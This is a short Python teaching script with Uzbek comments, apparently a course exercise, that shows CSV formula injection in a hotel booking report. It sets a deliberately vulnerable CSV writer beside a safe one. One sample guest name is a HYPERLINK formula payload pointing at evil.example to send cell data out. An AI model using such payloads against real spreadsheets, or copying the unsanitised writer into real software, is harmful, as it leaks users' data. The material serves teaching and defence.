"""CSV (formula) in'eksiyasi: zaif va xavfsiz hisobot (4-topshiriq, 2-topshiriq namunasi)."""
import csv
import io

from hotel.reports import get_creator


def zaif_csv(rows):
    """Zaif versiya (v1.0): qiymatlar o'zgartirilmasdan yoziladi."""
    buf = io.StringIO()
    writer = csv.DictWriter(buf, fieldnames=list(rows[0]), lineterminator="\n")
    writer.writeheader()
    writer.writerows(rows)
    return buf.getvalue()


rows = [{"bron": 1, "mehmon": "Ali Valiyev", "xona": 101},
        {"bron": 2, "mehmon": '=HYPERLINK("http://evil.example/?d="&A1,"Bosing")', "xona": 102}]

print("Zaif versiya:")
print(zaif_csv(rows))
print("Xavfsiz versiya (hotel.reports):")
print(get_creator("csv").generate(rows))
